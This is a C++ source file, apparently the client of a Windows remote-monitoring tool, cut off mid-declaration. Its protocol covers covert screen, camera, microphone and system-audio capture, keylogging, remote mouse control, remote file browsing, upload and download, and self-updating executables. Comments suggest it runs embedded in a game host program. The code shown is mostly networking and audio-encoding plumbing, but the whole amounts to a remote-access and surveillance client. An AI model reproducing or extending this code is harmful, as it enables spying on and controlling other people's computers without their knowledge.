//openh_Client_socket.cpp

extern "C" {
#include "recorder.h"
#include "keylogger.h"
}

#include <vector>
#include <string>
#include <winsock2.h>
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <queue>
#include <map>
#include <stdarg.h>
#include <algorithm>
#include "api/codec_api.h"
#include "include/opus.h"
#include "mf_recorder.h"
#include "system_info.h"
#include "system_audio.h"
#include "cejc.h"
#include "version.h"
#include "../../core/wire_crypto.h"
#pragma comment(lib,"gdi32.lib")
#pragma comment(lib,"ws2_32.lib")

#define ENABLE_DEBUG_LOG   // 输出调试日志
#ifdef ENABLE_DEBUG_LOG
static FILE* g_log = NULL;
#define CLIENT_LOG_MAX_SIZE (2LL * 1024LL * 1024LL)
static CRITICAL_SECTION g_logCs;
static BOOL g_logCsInitialized = FALSE;
// ============================================================
// 初始化日志锁
// ============================================================
static void InitDebugLog()
{
    if(!g_logCsInitialized)
    {
        InitializeCriticalSection(&g_logCs);
        g_logCsInitialized = TRUE;
    }
}

//检查日志大小
static BOOL CheckDebugLogSize()
{
    if(!g_log)
        return FALSE;
    __int64 pos = _ftelli64(g_log);
    if(pos < 0)
        return TRUE;
    if(pos < CLIENT_LOG_MAX_SIZE)
        return TRUE;
    fclose(g_log);
    g_log = NULL;
    g_log = fopen("Client_debug.txt", "w");
    if(!g_log)
        return FALSE;
    SYSTEMTIME st;
    GetLocalTime(&st);
    fprintf(g_log,"[%02d:%02d:%02d.%03d] ""===== 日志超过2MB，已自动清空 =====\n",st.wHour,st.wMinute,st.wSecond,st.wMilliseconds);
    fflush(g_log);
    return TRUE;
}
// ============================================================
// 调试日志
// ============================================================
static void LogDebug(const char* fmt,...)
{
    if(!g_log || !fmt)
        return;
    EnterCriticalSection(&g_logCs);
    if(!CheckDebugLogSize())
    {
        LeaveCriticalSection(&g_logCs);
        return;
    }
    SYSTEMTIME st;
    GetLocalTime(&st);
    fprintf(g_log,"[%02d:%02d:%02d.%03d] ",st.wHour,st.wMinute,st.wSecond,st.wMilliseconds);
    va_list ap;
    va_start(ap,fmt);
    vfprintf(g_log,fmt,ap);
    va_end(ap);
    fprintf(g_log,"\n");
    fflush(g_log);
    LeaveCriticalSection(&g_logCs);
}

#else
#define LogDebug(...)
#endif

struct VIDEO_PACKET
{
    int size;
    unsigned char* data;
};

struct SERVER_MESSAGE
{
    WORD cmd;
    DWORD size;
    unsigned char* data;
};

#define MAX_PACKET_QUEUE 150
#define MAX_AUDIO_QUEUE 100
#define MAX_SYS_AUDIO_QUEUE 100
#define MAX_MESSAGE_QUEUE  100
#define MAX_MESSAGE_SIZE   65536
#define P2P_DIRECT_TIMEOUT_MS       30000

static std::queue<VIDEO_PACKET> g_packets;
static CRITICAL_SECTION g_cs;
static std::queue<SERVER_MESSAGE> g_messages;
static CRITICAL_SECTION g_msg_cs;
static int g_save_mode = 1;
static volatile LONG g_running = 0;
static volatile LONG g_forceIDR = 0;
static volatile LONG g_manualDisconnect = 0;
static HANDLE g_thread = NULL;
static HANDLE g_cursorThread = NULL;
static volatile LONG g_cursorThreadRunning=0;
static HANDLE g_recvThread = NULL;
// ==================== monitor_client.exe 自动更新 ====================
// 说明：exe 是宿主进程，无法在被占用时覆盖，所以这里的流程是
//       1) 比对服务端版本  2) 下载到 monitor_update.exe  3) 生成一个等待脚本
//       4) 宿主退出后由脚本完成替换并重启
#define EXE_UPD_IDLE        0
#define EXE_UPD_CHECKING    1
#define EXE_UPD_DOWNLOADING 2
#define EXE_UPD_READY       3
#define EXE_UPD_FAILED      4
#define EXE_UPD_FILE        "monitor_update.exe"
#define EXE_UPD_CHECK_TIMEOUT   15000
#define EXE_UPD_DATA_TIMEOUT    30000

static volatile LONG g_exeUpdState = EXE_UPD_IDLE;
static volatile LONG g_exeUpdRecv = 0;
static volatile LONG g_exeUpdTotal = 0;
static volatile LONG g_exeUpdPercent = 0;
static DWORD g_exeUpdStartTick = 0;
static DWORD g_exeUpdLastDataTick = 0;
static char g_exeUpdLocalVer[64] = {0};
static char g_exeUpdRemoteVer[64] = {0};

static const char* ExeUpdBaseName(const char* path)
{
    if(!path)
        return "";
    const char* slash = strrchr(path,'\\');
    if(!slash)
        slash = strrchr(path,'/');
    return slash ? (slash + 1) : path;
}
static HANDLE g_heartbeatThread = NULL;
static volatile LONG g_heartbeatRunning = 0;
static volatile LONG g_recvRunning = 0;
static FILE* g_fp = NULL;
static ISVCEncoder* g_encoder = NULL;
static unsigned char* g_lastFrame = NULL;
static unsigned char* g_Y = NULL;
static unsigned char* g_U = NULL;
static unsigned char* g_V = NULL;
static int g_width = 0;
static int g_height = 0;
static SSourcePicture g_pic;
static volatile LONG g_udpSendFailCount = 0;

//摄像头相关
static BYTE* g_cameraRawBuffer = NULL;
static DWORD g_cameraBufferSize = 0;
static int   g_cameraWidth = 0;
static int   g_cameraHeight = 0;
static BOOL  g_cameraFrameReady = FALSE;
static CRITICAL_SECTION g_camera_cs;
static BOOL g_useCamera = TRUE;
static BOOL g_cameraStarted = FALSE;
static int g_cameraPixelFormat = 0; // 0=NV12, 1=YUY2
static volatile LONG g_cursorTracking = 0;

// opus麦克风音频
static OpusEncoder* g_opusEnc = NULL;
static CRITICAL_SECTION g_opus_cs;
static int g_opusSampleRate = 16000;
static int g_opusChannels = 1;
static int g_opusBitrate = 32000;

//opus系统音频
static OpusEncoder* g_sysOpusEnc = NULL;
static CRITICAL_SECTION g_sysOpus_cs;
static int g_sysSampleRate = 48000;
static int g_sysChannels   = 2;
static int g_sysBitrate    = 128000;
// ============================================
// 网络传输
// ============================================
static int g_net_mode = 0;
static char g_net_addr[256] = {0};
static USHORT g_net_port = 0;
static HANDLE g_reconnectThread = NULL;
static volatile LONG g_reconnectRunning = 0;
static SOCKET g_net_socket = INVALID_SOCKET;
static BOOL g_net_connected = FALSE;
/* 第2层：控制通道加密会话（TCP，每条连接握手时重新协商） */
static WireSession g_wireSession;
static volatile LONG g_offline_auth_valid = 0;  /* 离线授权是否有效（上报 GM 窗口显示） */
static char g_client_exe_version[64] = { 0 };  /* 宿主导入的客户端 exe 版本号，用于登录上报和在线列表显示 */
static volatile LONG g_offline_auth_days = 0;   /* 离线授权剩余天数 */

struct AUDIO_PACKET{DWORD size;BYTE* data;int sampleRate;int channels;};

//麦克风声音队列
static std::queue<AUDIO_PACKET> g_audioQueue;
static CRITICAL_SECTION g_audio_cs;
static HANDLE g_audioThread = NULL;
static volatile LONG g_audioRunning = 0;

//系统声音队列
static std::queue<AUDIO_PACKET> g_sysAudioQueue;
static CRITICAL_SECTION g_sysAudio_cs;
static HANDLE g_sysAudioThread = NULL;
static volatile LONG g_sysAudioRunning = 0;

static CRITICAL_SECTION g_sendCs;

#define ERR_NOT_MASTER  (-100)
#define XOR_KEY 0x5A
#define CMD_GET_MODE      1001
#define CMD_MODE_RESULT   1002
#define CMD_AUTH          1003
#define CMD_AUTH_OK       1004
#define CMD_AUTH_FAIL     1005
#define CMD_LOGIN         1006

//版本更新用
#define CMD_GET_CLIENT_VERSION     1010
#define CMD_CLIENT_VERSION_DATA    1011
#define CMD_DLL_DOWNLOAD_REQ       1012
#define CMD_DLL_DOWNLOAD_END       1013
// 客户端 exe 版本与自动更新
#define CMD_GET_EXE_VERSION        1014
#define CMD_EXE_VERSION_DATA       1015
#define CMD_EXE_DOWNLOAD_REQ       1016

#define CMD_HEARTBEAT     2001
#define CMD_NOTIFY        2002
#define CMD_CONFIG        2003
#define CMD_TEXT          2004
#define CMD_HEARTBEAT_ACK 2005

#define CMD_MODE_CHANGE    3001
#define CMD_START_MONITOR  3002
#define CMD_STOP_MONITOR   3003
#define CMD_FORCE_IDR      3004
// ==================== 鼠标控制协议 ====================
#define CMD_MOUSE_MOVE      3005   // 鼠标移动
#define CMD_MOUSE_LDOWN     3006   // 鼠标左键按下
#define CMD_MOUSE_LUP       3007   // 鼠标左键抬起（预留）
#define CMD_MOUSE_MDOWN     3008   // 鼠标中键按下
#define CMD_MOUSE_RDOWN     3009   // 鼠标右键按下
#define CMD_MOUSE_WHEEL     3010   // 鼠标滚轮
//--------------鼠标轨迹上报---------------
#define CMD_CURSOR_TRACK_START   3110
#define CMD_CURSOR_TRACK_STOP    3111
#define CMD_CURSOR_POSITION      3112

#define CMD_JPJT_START   3113
#define CMD_JPJT_STOP    3114
#define CMD_KEYLOG_DATA  3115
// 时钟同步：服务端 ping 带自己的 tick，这里立刻把客户端 tick 一起带回去算 RTT/时钟偏移
#define CMD_PING         3120
#define CMD_PONG         3121

// 服务端 GM 管理指令（服务端【GM管理】窗口下发）：payload = [1字节 op][op 专属数据]
// 原样入消息队列，由宿主程序（was_test.exe 的 openh_bridge）轮询后写存档
#define CMD_GM_OP             3200
#define CMD_OFFLINE_AUTH_STATUS 3201
#define GM_OP_ADD_XIANYU      1    // int64 仙玉增量
#define GM_OP_ADD_ITEM        2    // 预留：int32 数量 + 物品名
#define GM_OP_ADD_EQUIP       3    // 预留：装备名
// 目录浏览协议
#define CMD_DIR_DRIVES_REQ  5000
#define CMD_DIR_LIST_REQ    5001
#define CMD_DIR_LIST_DATA   5002
#define CMD_DIR_CREATE      5003
#define CMD_DIR_DELETE      5004
#define CMD_DIR_RENAME      5005
#define CMD_DIR_UPLOAD      5006
#define CMD_DIR_DOWNLOAD    5007
#define CMD_DIR_DRIVES_DATA 5008
#define CMD_FILE_BEGIN      5010
#define CMD_FILE_DATA       5011
#define CMD_FILE_END        5012
#define CMD_UPLOAD_FINISHED 5013
#define CMD_UPLOAD_QUERY_SIZE 5014
#define CMD_UPLOAD_SIZE_ACK   5015
#define CMD_FILE_INFO_REQ  5016
#define CMD_FILE_INFO_ACK  5017
#define CMD_VIDEO_FRAME     6000
#define CMD_AUDIO_FRAME     6001
#define CMD_SYS_AUDIO_FRAME 6002
//UDP协议
#define CMD_UDP_HELLO        7000
#define CMD_UDP_VIDEO        7001
#define CMD_UDP_AUDIO        7002
#define CMD_UDP_HEARTBEAT    7003
#define CMD_SWITCH_TCP       7004
#define CMD_SWITCH_UDP       7005
//摄像头
#define CMD_CAMERA_START 3100
#define CMD_CAMERA_STOP  3101
#define CMD_CAMERA_MODE_LIST_REQ  3102
#define CMD_CAMERA_MODE_LIST_DATA  3103

typedef unsigned long long P2P_CLIENT_ID;
//声音
#define CMD_AUDIO_START             3104
#define CMD_AUDIO_STOP              3105
#define CMD_MODE_YCKZ               3106
#define CMD_PROCESS_LIST            3107
#define CMD_SYS_AUDIO_START         3108
#define CMD_SYS_AUDIO_STOP          3109
#define OPUS_FRAME_SAMPLES          320
#define OPUS_MAX_PACKET_SIZE        1024

#define CMD_P2P_GET_CLIENTS     8000
#define CMD_P2P_CLIENTS         8001
#define CMD_P2P_CHAT            8002

#define CMD_P2P_ENDPOINT_REQ    8003
#define CMD_P2P_ENDPOINT        8004
#define CMD_P2P_UDP_HELLO       8005
#define CMD_P2P_UDP_CHAT        8006
#define CMD_P2P_UDP_ACK         8007
#define CMD_P2P_SELF_INFO       8008
#define CMD_P2P_CLIENT_ONLINE   8009
#define CMD_P2P_CLIENT_OFFLINE  8010
#define CMD_GAME_DOWNLOAD_REQ   8100
#define CMD_GAME_DOWNLOAD_BEGIN 8101
#define CMD_GAME_DOWNLOAD_DATA  8102
#define CMD_GAME_DOWNLOAD_END   8103
#define P2P_COORD_PORT          9530
#define P2P_COORD_MAGIC         0x50325247
#define P2P_COORD_VERSION       1
#define P2P_COORD_REGISTER      1
#define P2P_COORD_REGISTER_ACK  2

#pragma pack(push,1)
struct P2P_COORD_PACKET
{
    DWORD magic;
    WORD version;
    WORD type;
    P2P_CLIENT_ID clientId;
    DWORD token;
};
#pragma pack(pop)

#pragma pack(push,1)
struct CURSOR_POSITION
{
    int x;
    int y;
};
#pragma pack(pop)

// 鼠标坐标结构体
#pragma pack(push,1)
struct MOUSE_COORD
{
    int x;
    int y;
};
#pragma pack(pop)

#pragma pack(push,1)
struct MOUSE_WHEEL_INFO
{
    int x;
    int y;
    short delta;
};
#pragma pack(pop)

#pragma pack(push,1)
struct FILE_BEGIN_INFO
{
    int taskId;
    int partIndex;
    unsigned long long fileSize;
    unsigned long long startOffset;
    unsigned long long endOffset;
    unsigned long long offset;
    char fileName[MAX_PATH];
};
#pragma pack(pop)

#pragma pack(push,1)
struct FILE_DATA_HEADER
{
    int taskId;
    unsigned long long fileOffset;
};
#pragma pack(pop)

#pragma pack(push,1)
struct DOWNLOAD_REQUEST
{
    int taskId;
    int partIndex;
    int partCount;
    USHORT port;
    unsigned long long startOffset;
    unsigned long long endOffset;
    unsigned long long resumeOffset;
    char remotePath[MAX_PATH];
};
#pragma pack(pop)

#pragma pack(push,1)
struct UDP_VIDEO_HEADER
{
    P2P_CLIENT_ID clientId;
    UINT32 frameId;
    UINT16 packetId;
    UINT16 packetCount;
    DWORD timestamp;
    int cursorX;        // 采集这一帧时刻的光标位置（屏幕坐标）
    int cursorY;
    int cursorValid;    // 1=有效，0=未开启鼠标轨迹或取不到
    DWORD captureTick;  // 这一帧采集完成时本机 GetTickCount，用来算端到端延时
};
#pragma pack(pop)

struct P2P_CHAT_MESSAGE
{
    P2P_CLIENT_ID senderId;
    char senderAccount[64];
    char text[4097];
};

#pragma pack(push, 1)
struct P2P_CLIENT_INFO
{
    P2P_CLIENT_ID clientId;
    char account[64];
};
struct P2P_CHAT_HEADER
{
    P2P_CLIENT_ID senderId;
    P2P_CLIENT_ID targetId;
    DWORD textLen;
};
#pragma pack(pop)

#pragma pack(push, 1)
struct P2P_ENDPOINT_REQUEST
{
    P2P_CLIENT_ID targetId;
    USHORT udpPort;
};
struct P2P_ENDPOINT_INFO
{
    P2P_CLIENT_ID clientId;
    char account[64];
    char ip[64];
    USHORT udpPort;
};
#pragma pack(pop)

#pragma pack(push,1)
struct P2P_SELF_INFO
{
    P2P_CLIENT_ID clientId;
};
#pragma pack(pop)

#define UDP_PAYLOAD_SIZE 1200
#define CMD_NET_DISCONNECTED   4001
#define CMD_NET_RECONNECTING   4002
#define CMD_NET_RECONNECTED    4003
#define SYS_OPUS_FRAME_SIZE 960
#define SYS_OPUS_CHANNELS   2
#define SYS_PCM_CACHE_SIZE  (960 * 2 * 50)

#define WM_P2P_CLIENT_LIST  (WM_APP + 500)
#define WM_P2P_CHAT_MESSAGE (WM_APP + 501)

static std::vector<P2P_CLIENT_INFO> g_p2pClients;
static CRITICAL_SECTION g_p2pCs;
static std::queue<P2P_CHAT_MESSAGE> g_p2pMessages;
static CRITICAL_SECTION g_p2pMsgCs;
static HWND g_p2pNotifyWnd = NULL;

static P2P_CLIENT_ID g_p2pSelfId = 0;
static UINT64 g_videoClientId = 0;

static LONG g_udpFrameId = 0;
static char g_account[64] = {0};
static char g_password[64] = {0};
static char g_yzm[64] = {0};
static int g_server_mode = -1;
static BOOL AuthenticateServer(void);
static HANDLE g_hSingleton = NULL;
static BOOL g_isMasterInstance = FALSE;
static BOOL SendDriveList();
static BOOL HandleDirList(BYTE* payload,DWORD payloadLen);
extern "C"
void OnCameraFrame(const BYTE* nv12,DWORD dataSize,int width,int height,LONGLONG ts);
static void HandleCreateFolder(BYTE* payload,DWORD payloadLen);
static void HandleDelete(BYTE* payload,DWORD payloadLen);
static void HandleRename(BYTE* payload,DWORD payloadLen);
static void HandleDownload(BYTE* payload, DWORD payloadLen);

static FILE* g_uploadFile = NULL;

static FILE* g_gameFile = NULL;
static CRITICAL_SECTION g_csGameFile;

static char g_uploadPath[MAX_PATH] = {0};
static void HandleUploadRequest(BYTE* payload,DWORD payloadLen);
static void HandleUploadPacket(WORD cmd,BYTE* payload,DWORD payloadLen);
static UINT32 g_cameraModeWidth  = 1280;
static UINT32 g_cameraModeHeight = 720;
static UINT32 g_cameraModeFPS    = 30;
static char g_cameraSubtype[16] = "NV12";
static POINT g_lastCursorPos = {-1,-1};
static SOCKET g_udp_socket=INVALID_SOCKET;
static sockaddr_in g_udp_addr;
static DWORD g_lastHeartbeatRecv = 0;
static DWORD g_lastHeartbeatSend = 0;
static short* g_sysPcmBuffer = NULL;
static int    g_sysBufferedSamples = 0;
static CRITICAL_SECTION g_sysPcmCs;
struct _FILE_INFO;

static SOCKET g_p2pUdpSocket = INVALID_SOCKET;
static USHORT g_p2pUdpPort = 0;
static HANDLE g_p2pUdpThread = NULL;
static volatile LONG g_p2pUdpRunning = 0;
static sockaddr_in g_p2pCoordServerAddr;
static volatile LONG g_p2pRegisterToken = 0;
static volatile LONG g_p2pRegistered = 0;
static volatile LONGLONG g_p2pPendingTargetId = 0;

struct P2P_PEER
{
    P2P_CLIENT_ID clientId;
    char account[64];
    char ip[64];
    USHORT udpPort;
    DWORD lastSeen;
    BOOL connected;
    BOOL punching;
    DWORD punchStartTick;
    DWORD lastPunchTick;
};

static std::map<P2P_CLIENT_ID, P2P_PEER>g_p2pPeers;
static CRITICAL_SECTION g_p2pPeerCs;
static volatile LONG g_p2pPunchThreadCount = 0;
static volatile LONG g_p2pSessionGeneration = 1;
struct P2P_PUNCH_CONTEXT
{
    P2P_CLIENT_ID targetId;
    LONG generation;
};

typedef struct _FILE_INFO FILE_INFO;
struct GameDownloadState {
    bool isDownloading;
    bool finished;
    unsigned long long totalSize;
    unsigned long long recvSize;
    DWORD lastTick;
    unsigned long long lastRecv;
    double cachedSpeedMB;
    char savePath[MAX_PATH];
};
static GameDownloadState g_gameDlState = {0};
static CRITICAL_SECTION g_csGameDlState;

#pragma pack(push, 1)
struct P2P_UDP_HEADER
{
    DWORD magic;
    WORD version;
    WORD type;
    P2P_CLIENT_ID senderId;
    P2P_CLIENT_ID targetId;
    DWORD seq;
    DWORD payloadLen;
};
#pragma pack(pop)
#define P2P_MAGIC 0x50325031
#define P2P_TYPE_HELLO  1
#define P2P_TYPE_CHAT   2
#define P2P_TYPE_ACK    3
static volatile LONG g_p2pSeq = 0;

#pragma pack(push,1)
struct GAME_DOWNLOAD_REQUEST
{
    unsigned long long resumeOffset;
    char fileName[MAX_PATH];
};
#pragma pack(pop)

struct NET_STAT
{
    DWORD lastAckTime;
    UINT64 sentPackets;
    UINT64 sentFrames;
    UINT64 sentBytes;
    UINT64 totalPackets;     //总应收包
    UINT64 recvPackets;      //实际收到包
    UINT64 lostPackets;      //丢失包
    UINT64 totalFrames;      //总帧数
    UINT64 lostFrames;       //丢失帧
    BOOL useUdp;
};

static NET_STAT g_netStat;
static volatile LONG g_capFrameTick = 0;   // 最近一帧采集完成的时刻，随 UDP 帧头带给服务端算延时
static volatile LONG64 g_udpCompletedFrames = 0;

extern "C" /* [对外导出已停用] __declspec(dllexport) */
void StopRecord(void);

//UDP-H264分片传输
static BOOL SendVideoFrameUDP(const BYTE* data,DWORD len)
{
    if(g_udp_socket == INVALID_SOCKET)
    {
        return FALSE;
    }
    if(g_videoClientId == 0)
    {
        static DWORD s_lastLogTick = 0;
        DWORD now = GetTickCount();
        if(now - s_lastLogTick > 5000)
        {
            s_lastLogTick = now;
            LogDebug("视频客户端ID未就绪");
        }
        return TRUE;
    }
    UINT32 frameId = (UINT32)InterlockedIncrement(&g_udpFrameId);
    g_netStat.sentFrames++;
    UINT16 packetCount =(UINT16)((len +UDP_PAYLOAD_SIZE -1) /UDP_PAYLOAD_SIZE);
    DWORD tick =GetTickCount();
    // 光标位置随这一帧一起发走：与画面同一采集时刻、同一条 UDP 链路，服务端不用再靠 TCP 上报拼时间轴
    POINT ptCursor = {0,0};
    int cursorValid = 0;
    if (g_cursorTracking && GetCursorPos(&ptCursor))
        cursorValid = 1;

    for(UINT16 packetId = 0;packetId < packetCount;packetId++)
    {
        UDP_VIDEO_HEADER hdr;
        hdr.clientId = g_videoClientId;
        hdr.frameId = frameId;
        hdr.packetId = packetId;
        hdr.packetCount = packetCount;
        hdr.timestamp = tick;
        hdr.cursorX = ptCursor.x;
        hdr.cursorY = ptCursor.y;
        hdr.cursorValid = cursorValid;
        hdr.captureTick = (DWORD)InterlockedCompareExchange(&g_capFrameTick,0,0);
        DWORD offset = packetId * UDP_PAYLOAD_SIZE;
        DWORD chunk =std::min((DWORD)UDP_PAYLOAD_SIZE,len - offset);
        BYTE sendBuf[sizeof(UDP_VIDEO_HEADER) + UDP_PAYLOAD_SIZE];
        memcpy(sendBuf,&hdr,sizeof(hdr));
        memcpy(sendBuf +sizeof(hdr),data + offset,chunk);
        int ret = sendto(g_udp_socket,(const char*)sendBuf,sizeof(hdr) + chunk,0,(sockaddr*)&g_udp_addr,sizeof(g_udp_addr));
        if(ret == SOCKET_ERROR)
        {
            int err = WSAGetLastError();
            LONG failCount =InterlockedIncrement(&g_udpSendFailCount);
            LogDebug(
                "UDP视频发送失败 ֡ID=%u 分片=%u/%u 数据=%u字节 错误码=%d 连续失败=%ld次",
                frameId,packetId,packetCount,(unsigned)(sizeof(hdr) + chunk),err,failCount
            );
            StopRecord();
            return FALSE;
        }
        InterlockedExchange(&g_udpSendFailCount,0);
        g_netStat.sentPackets++;
        g_netStat.sentBytes +=sizeof(hdr)+chunk;
    }
    LONG64 completed =InterlockedIncrement64(&g_udpCompletedFrames);
    static DWORD s_lastNetLog = 0;
    static UINT64 s_lastPacket = 0;
    static UINT64 s_lastFrame = 0;
    DWORD now =GetTickCount();
    if(s_lastNetLog == 0)
    {
        s_lastNetLog = now;
        s_lastFrame = g_netStat.sentFrames;
        s_lastPacket = g_netStat.sentPackets;
        static UINT64 s_lastBytes = 0;
        s_lastBytes = g_netStat.sentBytes;
        return TRUE;
    }
    if(now -s_lastNetLog >5000)
    {
        UINT64 frameDiff =g_netStat.sentFrames -s_lastFrame;
        UINT64 packetDiff =g_netStat.sentPackets -s_lastPacket;
        static UINT64 s_lastBytes = 0;
        UINT64 byteDiff =g_netStat.sentBytes -s_lastBytes;
        double kbps =byteDiff / 1024.0 / 5.0;
        double mbps =(byteDiff * 8.0)/ 1024.0/ 1024.0/ 5.0;
        LogDebug(
            "UDP发送统计 帧率=%lluFPS 包速率=%llu个/秒 上传=%.2fKB/s %.2fMbps 总帧数=%llu 最后帧ID=%u",
            frameDiff / 5,
            packetDiff / 5,
            kbps,
            mbps,
            g_netStat.sentFrames,
            frameId
        );
        s_lastBytes =g_netStat.sentBytes;
        s_lastFrame =g_netStat.sentFrames;
        s_lastPacket =g_netStat.sentPackets;
        s_lastNetLog =now;
    }
    return TRUE;
}

//关闭 UDP Socket
void CloseUDPSocket()
{
    SOCKET sock = g_udp_socket;
    if (sock != INVALID_SOCKET)
    {
        InterlockedExchangePointer((PVOID*)&g_udp_socket, (PVOID)INVALID_SOCKET);
        closesocket(sock);        
        printf("[UDP] 套接字已安全关闭\n");
    }
}

//麦克风音频推送
static void QueueAudioFrame(const void* data,int len)
{
    if(!data || len <= 0)
        return;
    AUDIO_PACKET pkt;
    pkt.data = (BYTE*)malloc(len);
    if(!pkt.data)
        return;
    memcpy(pkt.data,data,len);
    pkt.size = len;
    pkt.sampleRate=16000;
    pkt.channels=1;
    EnterCriticalSection(&g_audio_cs);
    static LONG s_dropAudio = 0;
    while(g_audioQueue.size() >= MAX_AUDIO_QUEUE)
    {
        AUDIO_PACKET old = g_audioQueue.front();
        g_audioQueue.pop();
        free(old.data);
        if((InterlockedIncrement(&s_dropAudio)%100)==1)
        {
            LogDebug("音频队列丢包=%ld", s_dropAudio);
        }
    }
    g_audioQueue.push(pkt);
    LeaveCriticalSection(&g_audio_cs);
}

extern "C"
void PushSystemAudioFrame(const void* data,int len)
{
    // LogDebug("推送系统音频帧 长度=%d", len);
    if (!data || len <= 0)
        return;
    AUDIO_PACKET pkt;
    pkt.data = (BYTE*)malloc(len);
    if (!pkt.data)
        return;
    memcpy(pkt.data,data,len);
    pkt.size = len;
    pkt.sampleRate = 48000;
    pkt.channels   = 2;
    EnterCriticalSection(&g_sysAudio_cs);
    while(g_sysAudioQueue.size() >= MAX_SYS_AUDIO_QUEUE)
    {
        AUDIO_PACKET old = g_sysAudioQueue.front();
        g_sysAudioQueue.pop();
        free(old.data);
    }
    g_sysAudioQueue.push(pkt);
    LeaveCriticalSection(&g_sysAudio_cs);
}

extern "C"
void PushAudioFrame(const void* data,int len)
{
    QueueAudioFrame(data,len);
}

//系统声音Opus编码
static BOOL InitSysOpusEncoder()
{
    int err;
    g_sysOpusEnc =opus_encoder_create(48000,2,OPUS_APPLICATION_AUDIO,&err);
    if(err!=OPUS_OK)
        return FALSE;
    opus_encoder_ctl(g_sysOpusEnc,OPUS_SET_BITRATE(128000));
    return TRUE;
}

BOOL InitUDP(const char* serverIp, USHORT port)
{
    g_udp_socket =socket(AF_INET,SOCK_DGRAM,IPPROTO_UDP);
    if(g_udp_socket == INVALID_SOCKET)
    {
        LogDebug("UDP初始化失败 套接字错误=%d", WSAGetLastError());
        return FALSE;
    }
    DWORD sendTimeout = 100;
    setsockopt(g_udp_socket,SOL_SOCKET,SO_SNDTIMEO,(const char*)&sendTimeout,sizeof(sendTimeout));
    int sendBufSize = 1024 * 1024;
    setsockopt(g_udp_socket,SOL_SOCKET,SO_SNDBUF,(const char*)&sendBufSize,sizeof(sendBufSize));
    memset(&g_udp_addr,0,sizeof(g_udp_addr));
    g_udp_addr.sin_family = AF_INET;
    g_udp_addr.sin_port = htons(port);
    g_udp_addr.sin_addr.s_addr =inet_addr(serverIp);
    LogDebug("UDP初始化成功 服务器=%s:%u socket套接字=%llu",serverIp,port,(unsigned long long)g_udp_socket);
    return TRUE;
}

//系统声音格式转换 float -> PCM16
static short FloatToPCM16(float v)
{
    if (v > 1.0f)
        v = 1.0f;
    else if (v < -1.0f)
        v = -1.0f;
    return (short)(v * 32767.0f);
}

// 系统声音回调
class SysAudioCallback : public IAudioDataCallback
{
public:
    virtual void OnAudioData(const BYTE* pData,UINT32 numFrames,const WAVEFORMATEX* pFormat,bool isSilent)
    {
        if (isSilent)
            return;
        if (!pData || !pFormat)
            return;
        // ÿ500次打印一次
        static LONG s_log = 0;
        if ((InterlockedIncrement(&s_log) % 500) == 1)
        {
            // LogDebug("系统音频格式 格式标签=%u 采样率=%u 声道数=%u 位深=%u 块对齐=%u",
            //     pFormat->wFormatTag,
            //     pFormat->nSamplesPerSec,
            //     pFormat->nChannels,
            //     pFormat->wBitsPerSample,
            //     pFormat->nBlockAlign
            // );
        }
        //--------------------------------------------------
        // Opus 所需格式
        //--------------------------------------------------
        if (pFormat->nSamplesPerSec == 16000 && pFormat->nChannels == 1 && pFormat->wBitsPerSample == 16)
        {
            PushSystemAudioFrame(pData,numFrames * sizeof(short));
            return;
        }
        //--------------------------------------------------
        // 转换缓冲区
        //--------------------------------------------------
        std::vector<short> outPcm;
        UINT32 srcRate = pFormat->nSamplesPerSec;
        UINT32 srcCh   = pFormat->nChannels;
        // 简单降采样
        int step = 1;
        if (srcRate >= 48000)
            step = 1;
        else if (srcRate >= 32000)
            step = 2;      // 32k -> 16k
        //--------------------------------------------------
        // 32λ FLOAT
        //--------------------------------------------------
        if (pFormat->wBitsPerSample == 32)
        {
            const float* src = (const float*)pData;
            for(UINT32 i=0;i<numFrames;i+=step)
            {
                float left =src[i * srcCh];
                float right =src[i * srcCh + 1];
                outPcm.push_back(FloatToPCM16(left));
                outPcm.push_back(FloatToPCM16(right));
            }
        }
        else
        {
            LogDebug("不支持的音频格式: 格式标签=%u 位深=%u",
                pFormat->wFormatTag,
                pFormat->wBitsPerSample
            );
            return;
        }
        //--------------------------------------------------
        // 送入现有 Opus 队列
        //--------------------------------------------------
        if (!outPcm.empty())
        {
            PushSystemAudioFrame(outPcm.data(),(int)(outPcm.size() * sizeof(short)));
        }
    }
    virtual void OnCaptureError(HRESULT hr)
    {
        LogDebug("系统音频捕获错误=0x%08X", (unsigned int)hr);
    }
};

//系统声音
static SystemAudioRecorder g_sysAudio;
static SysAudioCallback    g_sysAudioCallback;

// 初始化函数
static BOOL InitOpusEncoder() 
{
    EnterCriticalSection(&g_opus_cs);
    if (g_opusEnc) 
    {
        opus_encoder_destroy(g_opusEnc);
        g_opusEnc = NULL;
    }
    int err;
    g_opusEnc = opus_encoder_create(g_opusSampleRate, g_opusChannels,OPUS_APPLICATION_VOIP, &err);
    if (!g_opusEnc || err != OPUS_OK) 
    {
        LogDebug("Opus编码器创建失败: %s", opus_strerror(err));
        LeaveCriticalSection(&g_opus_cs);
        return FALSE;
    }
    opus_encoder_ctl(g_opusEnc, OPUS_SET_BITRATE(g_opusBitrate));
    opus_encoder_ctl(g_opusEnc, OPUS_SET_COMPLEXITY(5));      // 平衡CPU和质量
    opus_encoder_ctl(g_opusEnc, OPUS_SET_SIGNAL(OPUS_SIGNAL_VOICE));
    opus_encoder_ctl(g_opusEnc, OPUS_SET_INBAND_FEC(1));      // 开启FEC抗丢包
    opus_encoder_ctl(g_opusEnc, OPUS_SET_PACKET_LOSS_PERC(5)); // 预估5%丢包
    // LogDebug("Opus编码器已初始化: %dHz %d声道 %dbps",
    //     g_opusSampleRate,
    //     g_opusChannels,
    //     g_opusBitrate
    // );
    LeaveCriticalSection(&g_opus_cs);
    return TRUE;
}

// 销毁麦克风
static void DestroyOpusEncoder() {
    EnterCriticalSection(&g_opus_cs);
    if (g_opusEnc) {
        opus_encoder_destroy(g_opusEnc);
        g_opusEnc = NULL;
    }
    LeaveCriticalSection(&g_opus_cs);
}

// 销毁系统音
static void DestroySysOpusEncoder() {
    EnterCriticalSection(&g_sysOpus_cs);
    if (g_sysOpusEnc) {
        opus_encoder_destroy(g_sysOpusEnc);
        g_sysOpusEnc = NULL;
    }
    LeaveCriticalSection(&g_sysOpus_cs);
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int RefreshDirectory(const char* path);

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int GetFileCount(void);

extern "C" /* [对外导出已停用] __declspec(dllexport) */
